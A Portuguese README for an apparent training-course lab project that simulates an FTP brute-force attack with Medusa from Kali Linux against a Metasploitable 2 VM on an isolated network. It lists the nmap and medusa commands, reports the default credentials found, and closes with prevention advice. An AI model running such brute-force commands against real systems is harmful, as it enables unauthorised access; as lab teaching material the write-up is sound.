# ataque-brute-force-medusa-kali

# Simulando Ataque de Brute Force com Medusa e Kali Linux

Projeto do desafio da DIO - Ambiente controlado com Kali Linux + Metasploitable 2 no VirtualBox (rede host-only).

## O que eu fiz
- Configurei 2 VMs no VirtualBox (Kali + Metasploitable 2)
- Encontrei o alvo com ping e nmap
- Simulei brute force em FTP com Medusa
- Validei o acesso com login FTP

## Comandos usados
```bash
ping -c 3 192.168.56.101
nmap -sV -p 21,22,80,139,445 192.168.56.101
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp
ftp 192.168.56.101
```
## Resultado
Usuário encontrado: msfadmin / msfadmin
Login FTP bem-sucedido e listagem do diretório.

## Como se prevenir
- Usar senhas fortes e únicas
- Bloquear após várias tentativas erradas (fail2ban)
- Desativar FTP e usar SFTP/SSH com chave
- Monitorar logs de autenticação
